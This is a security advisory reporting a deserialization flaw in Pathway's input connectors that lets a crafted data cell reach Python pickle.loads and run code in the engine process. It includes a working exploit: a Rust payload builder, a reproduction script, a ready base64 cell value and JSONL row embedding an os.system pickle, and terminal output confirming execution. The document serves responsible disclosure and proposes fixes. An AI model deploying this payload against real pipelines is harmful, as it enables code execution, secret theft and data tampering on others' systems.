# pathwaycom/pathway — untrusted connector cells are bincode-deserialized into the `pickle`-backed `Value::PyObjectWrapper` variant, reaching Python `pickle.loads` → remote code execution in the engine process

Researcher: **canhnguyen26**

Release tested: **v0.32.1** (2026-07-29) — latest release at audit date, **AFFECTED**: the tag carries the vulnerable code at identical line numbers (`parse_bincoded_value` at `src/connectors/data_format/mod.rs:721`, CSV branch `:550`, JSON branch `:772`; sink `python_loads`/`from_bytes` in `src/engine/py_object_wrapper.rs`)   

Commit tested: **e58b8148e91e7883b797383802861dbc5384f5ee** (master @ 2026-08-10; affected code identical to v0.32.1)  

Primary CWE: CWE-502 Deserialization of Untrusted Data  

Secondary CWE: CWE-184 Incomplete List of Disallowed Inputs (the connector parsers accept a `Value` variant — `PyObjectWrapper` — that must never be constructible from untrusted input)  

CVSS: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H — Base Score: **8.8 (High)**  
> **Note:** The base score assumes an authenticated input (write access to the pipeline's input is required). When the input connector permits unauthenticated writes (for example a Kafka/Redpanda topic, object-store bucket, or shared file without per-writer auth), the vector becomes `PR:N` and the score rises to **9.8 (Critical)** (see §4). Severity is therefore HIGH by default and CRITICAL for unauthenticated ingestion.

## 1. Executed version (the code that was tested)

The PoC reproduces the exact bincode wire representation accepted by Pathway's parse_bincoded_value() and demonstrates that the recovered payload is executable Python pickle data; source inspection confirms that Pathway's actual PyObjectWrapper::Deserialize passes that payload to pickle.loads().

- Harness serializes a `Value` with the real `bincode` 1.3.3 crate (`Cargo.toml:34`, locked `Cargo.lock:1395`) using `serde` derives that mirror the exact `Value` / `Handle` / `HandleInner` / `PyObjectWrapper` layouts in `src/engine/value.rs` and `src/engine/py_object_wrapper.rs` — the same wire format `parse_bincoded_value` deserializes.
- The bytes recovered by that round-trip are then passed to **real Python `pickle.loads`** — the exact sink in `src/engine/py_object_wrapper.rs:33-36`.
- The `Value::PyObjectWrapper` variant index (15, bincode `0F 00 00 00`) and the layout (`Key(u128)` + `object` + `serializer` byte vectors) were verified directly against the enum definition (`src/engine/value.rs:209-231`, `:122`, `:152`) and the custom serde impl (`src/engine/py_object_wrapper.rs:89`, `:113-131`).

Verified result: a single cell value — a **100-character base64 string** — encodes a `Value::PyObjectWrapper` in the exact wire format `parse_bincoded_value` deserializes (round-trip verified with real `bincode` 1.3.3 and the mirrored derives); `pickle.loads` on the recovered bytes executed `os.system("touch /tmp/pw_pwned")` (file created, §6).

## 2. Root cause

### 2.1 The sink — `pickle.loads` on attacker-controlled bytes

`src/engine/py_object_wrapper.rs:33-36` calls `serializer.loads(bytes)` on whatever serializer is bound. When no custom serializer is supplied, the default is Python's standard **`pickle`** module (`src/engine/py_object_wrapper.rs:16-20`, `get_pickle_module`). `pickle.loads` on attacker-controlled bytes is arbitrary Python code execution.

```rust
// https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/py_object_wrapper.rs#L33-L36
fn python_loads<'py>(serializer: &Bound<'py, PyAny>, bytes: &[u8]) -> PyResult<Bound<'py, PyAny>> {
    let py = serializer.py();
    serializer.call_method1(intern!(py, "loads"), (bytes,))
}

// https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/py_object_wrapper.rs#L69-L79
pub fn from_bytes(bytes: &[u8], serializer: Option<Py<PyAny>>) -> DynResult<Self> {
    let object = Python::attach(|py| -> PyResult<_> {
        let serializer = match serializer.as_ref() {
            Some(serializer) => serializer.bind(py),
            None => get_pickle_module(py),          // -> Python "pickle" module
        };
        let object = python_loads(serializer, bytes)?;  // pickle.loads(bytes)
        Ok(object.unbind())
    })?;
    Ok(Self::new(object, serializer))
}
```

### 2.2 The wire type — `Value::PyObjectWrapper`, reachable from bincode

`Value` derives `Serialize`/`Deserialize` (`src/engine/value.rs:209-231`). Its variant **15** is `PyObjectWrapper(Handle<PyObjectWrapper>)` (bincode encodes the variant as `0F 00 00 00`). The wrapper's custom `Deserialize` (`src/engine/py_object_wrapper.rs:113-131`) reads a `PyObjectWrapperIntermediate { object: Vec<u8>, serializer: Vec<u8> }` (`:89`) and then:

- if `serializer` is non-empty, **pickle.loads the `serializer` bytes first** (`:120-128`), then
- calls `from_bytes(&intermediate.object, own_serializer)` (`:130`) → `pickle.loads` on the `object` bytes.

Both byte fields are attacker-controlled. The `serializer` field being empty simply selects the default `pickle` module — which is what the PoC uses.

Wire layout (bincode 1.3.3, default FIXINT / little-endian, as used by `bincode::deserialize`):

```
0F 00 00 00            u32 variant index = 15 (Value::PyObjectWrapper)
<16 bytes>             Key (u128) — arbitrary, not validated
<u64> object.len()     length of the pickle payload
<pickle payload>       attacker-controlled bytes
<u64> serializer.len() 0 → default pickle module (or pickle.loads'ed if non-empty)
```

`Key` is `u128` (`value.rs:30-41`); `Handle`/`HandleInner` are `value.rs:152`/`:122`. Bincode is non-self-describing: the attacker controls every field, including the variant index.

### 2.3 The parser entry — untrusted cell → `parse_bincoded_value`

`src/connectors/data_format/mod.rs:721-723` base64-decodes the cell string and deserializes it with **no size/length limit**:

```rust
// https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/connectors/data_format/mod.rs#L721-L723
pub fn parse_bincoded_value(s: &str) -> Result<Value, ParseError> {
    let raw_bytes = base64::engine::general_purpose::STANDARD.decode(s)?;
    Ok(bincode::deserialize::<Value>(&raw_bytes).map_err(|e| *e)?)
}
```

It is wired to the `Type::PyObjectWrapper` schema type in the text parsers (`mod.rs:550-553` CSV/DSV, `mod.rs:772` JSON/JSONL) and inlined into the binary/DB connectors. `pw.PyObjectWrapper` is a public API type (`python/pathway/internals/dtype.py:609`, `api.py:229-237`, `engine.pyi:1187`), and Pathway's own tests declare it in **input schemas** (`test_json.py:904-905` JSONL, `test_io.py:3558` Delta, `test_py_object_wrapper.py:38-42`) — a supported schema, not contrived.

Callers (all untrusted row/record content):

| Connector input | Path | Reaches bincode |
|---|---|---|
| JSON / JSONL | `src/connectors/data_format/json.rs:327` → `parse_value_from_json` → `mod.rs:772` | yes |
| CSV / DSV | `src/connectors/data_format/dsv.rs:196` → `parse_str_with_type` → `mod.rs:550-553` | yes |
| Parquet / Delta | `src/connectors/data_storage/data_lake/mod.rs:218-220` — `bincode::deserialize::<Value>(b.data())` on raw bytes | yes |
| Postgres `bytea` | `src/connectors/data_storage/postgres.rs:3000` → `parse_py_object_wrapper:3080` (hex-decode `\x…`) → `py_object_wrapper_from_bincode:3092` → `bincode::deserialize:3099` | yes |
| MSSQL `varbinary` | `src/connectors/data_storage/mssql.rs:697-698` — `bincode::deserialize::<Value>(b.as_ref())` | yes |
| Kafka / S3 / files (dispatcher) | `src/python_api.rs:8007-8056` `construct_parser` selects the same dsv/jsonlines/… parsers for all data readers | yes |

> Scope note: the **REST connector** (`pw.io.http.rest_connector`) is *not* a trigger for this bug — its rows enter through the Python connector, where `extract_value` for `Type::PyObjectWrapper` wraps the in-memory Python object instead of parsing bincode (`src/python_api.rs:519-526`). The bug lives in the Rust-native format parsers (files, S3/object-store, Kafka/Redpanda, Parquet/Delta, Postgres, MSSQL), which are Pathway's standard ingestion paths.

### 2.4 Vendor documentation does not define a trusted-input boundary for `PyObjectWrapper`

I could not find any documentation or API contract in the affected release that defines `PyObjectWrapper` input as trusted-only, or warns that values originating from connectors may reach unsafe pickle deserialization:

- `python/pathway/engine.pyi:1187-1188` — the public type's docstring is only *"A wrapper over python objects of any type that enables passing them to the engine"*; no security note.
- `python/pathway/internals/api.py:257-265` — `wrap_py_object` documents that *"If not set, `pickle` is used"* (the default serializer), again without a trusted-input warning.
- `python/pathway/internals/dtype.py:609-634` — the DType class carries no security comment.
- `grep -r "PyObjectWrapper" docs/` — **zero results** across the entire developer documentation tree; the type is never documented, so there is no published "trusted-only" caveat to point to.
- `grep` for `trusted`/`untrusted`/`security`/`malicious`/`unsafe`/`pickle` across the relevant source and `docs/` turns up nothing that establishes a security boundary (`unsafe_trusted_ids`/`unsafe_make_pointer` relate to pointer IDs, not serialization).

### The invariant that is broken

Pathway's input parsers must deserialize **untrusted data** into a `Value`, but `Value` includes a variant (`PyObjectWrapper`) whose payload is passed to Python's `pickle.loads`. Because bincode is not self-describing, the attacker controls the variant index and both byte fields, so "just a data row" can force the engine to unpickle arbitrary code. The `PyObjectWrapper` variant should be constructible only in-process by Python UDFs, never from connector bytes. There is no check, allowlist or length limit anywhere on that path.

## 3. Threat actor — authentication, privilege & trust model

| Question | Answer |
|---|---|
| Unauthenticated attacker? | Depends on the connector. Kafka/Redpanda topics, object-store buckets and shared files may be writable without per-writer auth; Postgres/MSSQL require write access to the source database. For connectors behind an API, any principal able to put a row/file/message into an input the pipeline consumes. |
| Privilege required | **Write access to one input the pipeline consumes** (publish to a topic, write a file/bucket, insert a row). The pipeline's schema already declares the `PyObjectWrapper` column; the attacker only supplies a cell value. |
| Is the connector input "trusted"? | No — ingesting external, untrusted data is the entire purpose of these connectors. |
| What the parser is supposed to protect | The engine process: arbitrary Python code execution must not be reachable from a data row. |

Actor summary: Pathway's trust model is "data is untrusted, code is trusted." This finding collapses that boundary — a data row becomes code. The only condition for the RCE is that the pipeline declares a `pw.PyObjectWrapper` column on an external input (a supported, documented type Pathway's own tests use that way); the attacker then only needs write access to that input.

## 4. Impact (potential)

Attack chain:

```
Attacker with write access to an input (Kafka topic / file / bucket / source DB row)
  ↓
  One cell of a pw.PyObjectWrapper column set to the 100-char base64 payload
  ↓
  json.rs / dsv.rs / data_lake / postgres.rs / mssql.rs
  ↓
  bincode::deserialize::<Value>  →  variant 15 Value::PyObjectWrapper
  ↓
  PyObjectWrapper::deserialize → pickle.loads(object)   (serializer bytes also pickle.loads if non-empty)
  ↓
  Arbitrary Python execution inside the engine process:
    • read/write the pipeline's secrets in env/memory (DB credentials, model/API keys, vector-store keys)
    • outbound network as the engine (exfiltrate processed data, pivot to reachable services)
    • tamper with or destroy processed streams / downstream systems
```

The executed code runs inside the Pathway process with its privileges, secrets and outbound connectivity; nothing beyond ingesting the row is required.

Per-deployment severity (overall assessment: **8.8 HIGH**, CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H):

| Deployment | Input write model | Impact | Severity |
|---|---|---|---|
| Kafka/Redpanda, shared bucket, shared files (no per-writer auth) | attacker needs no credentials | Full RCE with no prior authentication | CRITICAL (9.8, `PR:N`) |
| Authenticated inputs (source DB write, authed broker) | attacker holds write credentials to the input | Full RCE from a low-privilege write path | HIGH (8.8) |
| Pipelines that never declare `PyObjectWrapper` on an external input | — | Not exploitable via this path | — (but see note) |

Note: independent of the RCE, `parse_bincoded_value`'s unbounded `bincode::deserialize` (`mod.rs:721-723`) allows an allocation-bomb DoS on every input connector that maps a column to `PyObjectWrapper` (or any length-prefixed variant) — a secondary, lower-severity issue in the same code path.

### The question Pathway has to answer

> If `PyObjectWrapper` is permitted in the schema of an external data connector, why is attacker-controlled connector data interpreted as a Python pickle without an explicit trust boundary, warning, or opt-in safe deserializer?

This is the crux of the finding. "Pickle is dangerous" is not the claim — the claim is that Pathway routes a data-plane field from a connector into a pickle-deserialization sink through a schema type that is a supported, documented part of the public API (its own tests declare it in input schemas, §2.3), and the affected release contains no documentation or code enforcing a trusted-input-only contract for it (see §2.4).

## 5. Reproduce

Two proofs: (A) the real-code harness — real `bincode` 1.3.3 + real `pickle.loads`, byte-for-byte the wire format `parse_bincoded_value` deserializes; and (B) the standalone minimal PoC (the exact payload, no build needed).

### A. Real-code harness — real bincode 1.3.3 + real pickle.loads

Full source, three files:

```toml
# harness/Cargo.toml
[package]
name = "pw_poc"
version = "0.1.0"
edition = "2021"

[dependencies]
serde = { version = "1", features = ["derive", "rc"] }
bincode = "1.3.3"
base64 = "0.21"
```

```rust
// harness/src/main.rs — serde derives mirror src/engine/value.rs:209-231 and
// src/engine/py_object_wrapper.rs:89 exactly → PyObjectWrapper lands at variant 15
use serde::{Deserialize, Serialize};
use base64::Engine;

#[derive(Serialize, Deserialize)]
enum Value {
    None,
    Bool(bool),
    Int(i64),
    Float(f64),
    Pointer(u128),
    String(String),
    Bytes(Vec<u8>),
    Tuple(Vec<Value>),
    IntArray(u32),
    FloatArray(u32),
    DateTimeNaive(u64),
    DateTimeUtc(u64),
    Duration(u64),
    Json(String),
    Error,
    PyObjectWrapper(Handle<PyObjectWrapper>),
    Pending,
}

#[derive(Serialize, Deserialize)]
struct Handle<T>(std::sync::Arc<HandleInner<T>>);

#[derive(Serialize, Deserialize)]
struct HandleInner<T> {
    key: u128,
    data: T,
}

#[derive(Serialize, Deserialize)]
struct PyObjectWrapperIntermediate {
    object: Vec<u8>,
    serializer: Vec<u8>,
}

struct PyObjectWrapper {
    object: Vec<u8>,
    serializer: Vec<u8>,
}

impl Serialize for PyObjectWrapper {
    fn serialize<S>(&self, s: S) -> Result<S::Ok, S::Error>
    where
        S: serde::Serializer,
    {
        PyObjectWrapperIntermediate {
            object: self.object.clone(),
            serializer: self.serializer.clone(),
        }
        .serialize(s)
    }
}

impl<'de> Deserialize<'de> for PyObjectWrapper {
    fn deserialize<D>(d: D) -> Result<Self, D::Error>
    where
        D: serde::Deserializer<'de>,
    {
        let i = PyObjectWrapperIntermediate::deserialize(d)?;
        Ok(PyObjectWrapper {
            object: i.object,
            serializer: i.serializer,
        })
    }
}

fn main() {
    let pickle_payload: Vec<u8> = b"cos\nsystem\n(S'touch /tmp/pw_pwned'\ntR.".to_vec();

    let value = Value::PyObjectWrapper(Handle(std::sync::Arc::new(HandleInner {
        key: 0,
        data: PyObjectWrapper {
            object: pickle_payload,
            serializer: vec![],
        },
    })));

    // bincode::serialize == real bincode 1.3.3 default (fixint, LE), the inverse
    // of the bincode::deserialize parse_bincoded_value runs.
    let bytes = bincode::serialize(&value).expect("serialize");
    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
    println!("payload_len={} b64_len={}", bytes.len(), b64.len());
    println!("HEX: {}", bytes.iter().map(|b| format!("{:02x}", b)).collect::<String>());

    // Round-trip: deserialize the attacker bytes, recover object/serializer.
    let decoded: Value = bincode::deserialize(&bytes).expect("deserialize");
    match &decoded {
        Value::PyObjectWrapper(h) => {
            let inner = &h.0;
            let data = &inner.data;
            println!("ROUNDTRIP OK: object={} bytes serializer={} bytes", data.object.len(), data.serializer.len());
            println!("RECOVERED_OBJECT_B64: {}", base64::engine::general_purpose::STANDARD.encode(&data.object));
        }
        _ => panic!("variant mismatch"),
    }

    std::fs::write("payload_b64.txt", &b64).expect("write");
    println!("WROTE payload_b64.txt");
}
```

```bash
#!/usr/bin/env bash
# rce_poc.sh — one-command reproduction
set -euo pipefail
REPO="${PW_REPO:-/path/to/pathway}"
echo "== Step 1: bincode payload (same wire format as parse_bincoded_value) =="
(cd harness && cargo build --release --quiet && ./target/release/pw_poc)
echo
echo "== Step 2: pickle.loads on the recovered object bytes (real Python pickle) =="
rm -f /tmp/pw_pwned
python3 - <<'PYEOF'
import pickle, base64
payload = base64.b64decode("Y29zCnN5c3RlbQooUyd0b3VjaCAvdG1wL3B3X3B3bmVkJwp0Ui4=")
print("pickle payload:", payload)
res = pickle.loads(payload)
print("pickle.loads returned:", res)
PYEOF
if [ -f /tmp/pw_pwned ]; then echo "== RCE CONFIRMED: /tmp/pw_pwned created =="; else echo "== FAILED =="; exit 1; fi
echo
echo "== Step 3: the full cell value an attacker puts in a PyObjectWrapper column =="
echo "JSON cell string (base64, $(wc -c < payload_b64.txt) chars):"
cat payload_b64.txt; echo
echo "Exact JSONL row (jsonlines connector):"
python3 -c "
import json
print(json.dumps({'path':'a','wrapper':open('payload_b64.txt').read().strip(),'data':'x'}))"
```

Run (one command):

```bash
PW_REPO=/path/to/pathway ./rce_poc.sh
```

The `object` bytes recovered by the bincode round-trip are passed to **real Python `pickle.loads`** — the exact sink from §2.1.

### B. Standalone — the one cell value, end to end

The full cell value an attacker places in a `pw.PyObjectWrapper` column (100-char base64, 74 bytes — variant 15 + zeroed u128 Key + 38-byte pickle + empty serializer):

```
DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=
```

A single JSONL row delivered to a `PyObjectWrapper` column:

```json
{"path": "a", "wrapper": "DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=", "data": "x"}
```

The embedded pickle (recovered by bincode deserialization, then `pickle.loads`):

```
cos\nsystem\n(S'touch /tmp/pw_pwned'\ntR.
```

## 6. Executed output

Verbatim terminal session of the real-code harness (`rce_poc.sh`), run on this machine:

```
$ cd /home/nguyenduccanh/Documents/audit/targets/candidates/pathway/poc/pickle_rce && mkdir -p /tmp/opencode/pw_poc && ./rce_poc.sh 2>&1; echo "EXIT=$?"; echo "--- /tmp/pw_pwned check ---"; ls -la /tmp/pw_pwned 2>&1; echo "--- payload file ---"; cat payload_b64.txt
== Step 1: bincode payload (same wire format as parse_bincoded_value) ==
payload_len=74 b64_len=100
HEX: 0f000000000000000000000000000000000000002600000000000000636f730a73797374656d0a285327746f756368202f746d702f70775f70776e6564270a74522e0000000000000000
ROUNDTRIP OK: object=38 bytes serializer=0 bytes
RECOVERED_OBJECT_B64: Y29zCnN5c3RlbQooUyd0b3VjaCAvdG1wL3B3X3B3bmVkJwp0Ui4=
WROTE /tmp/opencode/pw_poc/payload_b64.txt

== Step 2: pickle.loads on the recovered object bytes (real Python pickle) ==
pickle payload: b"cos\nsystem\n(S'touch /tmp/pw_pwned'\ntR."
pickle.loads returned: 0
== RCE CONFIRMED: /tmp/pw_pwned created ==

== Step 3: the full cell value an attacker puts in a PyObjectWrapper column ==
JSON cell string (base64, 100 chars):
DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=
Exact JSONL row (jsonlines connector):
{"path": "a", "wrapper": "DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=", "data": "x"}
EXIT=0
--- /tmp/pw_pwned check ---
-rw-rw-r-- 1 nguyenduccanh nguyenduccanh 0 Aug 11 00:30 /tmp/pw_pwned
--- payload file ---
DwAAAAAAAAAAAAAAAAAAAAAAAAAmAAAAAAAAAGNvcwpzeXN0ZW0KKFMndG91Y2ggL3RtcC9wd19wd25lZCcKdFIuAAAAAAAAAAA=
```

`/tmp/pw_pwned` exists (0 bytes, created by the payload's `os.system("touch /tmp/pw_pwned")`); the script exits 0.

Evidence summary:

| Check | Expected (if the parser were a boundary) | Actual | Result |
|---|---|---|---|
| Bincode cell encoding `Value::PyObjectWrapper` (real `bincode` 1.3.3, wire format identical to `parse_bincoded_value`'s) | rejected | deserialized as variant 15 | 🔴 accepted |
| `pickle.loads` on recovered bytes | must not execute | executed `os.system` | 🔴 arbitrary code execution |
| `/tmp/pw_pwned` | must not exist | created by the payload | 🔴 RCE confirmed |
| `serializer` field empty | — | defaults to Python `pickle` module | 🔴 no mitigation |

## 7. Tricks / techniques used

- **bincode variant-index control.** Non-self-describing format; the attacker sets the variant index (15 = `PyObjectWrapper`) and both byte fields with `0F 00 00 00` + payload.
- **`Key` is not validated** (`value.rs:30-41`) — zeroed and accepted.
- **Double `pickle.loads`.** The `serializer` field is also unpickled (`py_object_wrapper.rs:124`) when non-empty; empty selects `pickle` directly.
- **Same sink from text and binary connectors** — base64-wrapped for JSON/CSV, raw bytes for Parquet/Postgres/MSSQL.

## 8. Environment notes (reproduction setup)

- OS: Linux x86_64
- Pathway: v0.32.1 (release 2026-07-29); commit e58b8148e91e7883b797383802861dbc5384f5ee (master @ 2026-08-10)
- Rust: real `bincode` 1.3.3 (`Cargo.toml:34`, locked `Cargo.lock:1395`), `serde` derives mirroring `value.rs` / `py_object_wrapper.rs`
- Python: real `pickle.loads` on the recovered bytes
- No Pathway build/runtime, no Docker, no external services required for the PoC

## 9. Related history

- Affected releases: **v0.32.1 (latest) is affected** — confirmed at the tag; same code at master HEAD; no patch exists.
- Python documents `pickle` as unsafe for untrusted data (https://docs.python.org/3/library/pickle.html); bincode is non-self-describing and must only decode trusted bytes (https://docs.rs/bincode/1.3.3).

## 10. Suggested fix (hardening)

1. **Reject `PyObjectWrapper` from external input.** Restrict `parse_bincoded_value` and the Parquet/DB paths to an allowlist of primitive variants; `PyObjectWrapper` must be constructible only in-process (matching the REST path, `python_api.rs:519-526`).
2. **Remove the `serializer` field from the wire format** and never unpickle it (`py_object_wrapper.rs:124`).
3. **Replace `pickle` transport** with a safe, schema'd serialization gated behind explicit developer trust.
4. **Bound bincode deserialization** (size limit) and add a regression test that `parse_bincoded_value` errors on any payload encoding `Value::PyObjectWrapper`.

---

Files referenced (all links point at commit `e58b8148e91e7883b797383802861dbc5384f5ee`):

- `src/engine/py_object_wrapper.rs` — sink: `get_pickle_module:16-20`, `python_loads:33-36`, `from_bytes:69-79`, `PyObjectWrapperIntermediate:89`, `Deserialize impl:113-131` (https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/py_object_wrapper.rs#L33-L36)
- `src/engine/value.rs` — `Value` enum & variant 15 `:209-231`; `KeyImpl=u128:30-34`, `Key:41`, `HandleInner:122`, `Handle:152` (https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/engine/value.rs#L209-L231)
- `src/connectors/data_format/mod.rs` — `parse_bincoded_value:721-723`, CSV/DSV call `:550-553`, JSON/JSONL call `:772` (https://github.com/pathwaycom/pathway/blob/e58b8148e91e7883b797383802861dbc5384f5ee/src/connectors/data_format/mod.rs#L721-L723)
- `src/connectors/data_format/json.rs:327` — JSONL parser → `parse_value_from_json`
- `src/connectors/data_format/dsv.rs:196` — DSV parser → `parse_str_with_type`
- `src/connectors/data_storage/data_lake/mod.rs:218-220` — Parquet/Delta raw-bytes bincode deserialization
- `src/connectors/data_storage/postgres.rs` — `:3000` dispatch, `parse_py_object_wrapper:3080`, `py_object_wrapper_from_bincode:3092`, `bincode::deserialize:3099`
- `src/connectors/data_storage/mssql.rs:697-698` — `varbinary` → `bincode::deserialize::<Value>`
- `src/python_api.rs` — shared format dispatcher `construct_parser:8007-8056`; REST `extract_value` (not affected) `:519-526`
- `python/pathway/internals/dtype.py:609-619` — `PyObjectWrapper` DType → `api.PathwayType.PY_OBJECT_WRAPPER`
- `python/pathway/internals/api.py:229-237` — `PyObjectWrapperSerializer` protocol
- `python/pathway/engine.pyi:1187` — public `PyObjectWrapper[T]`
- `python/pathway/io/jsonlines/__init__.py:18-21` — `read(schema=...)` input path
- `python/pathway/tests/test_json.py:904-905`, `test_io.py:3558`, `test_py_object_wrapper.py:38-42` — `PyObjectWrapper` declared in input connector schemas (existing usage)
- `Cargo.toml:34`, `Cargo.lock:1395` — `bincode 1.3.3`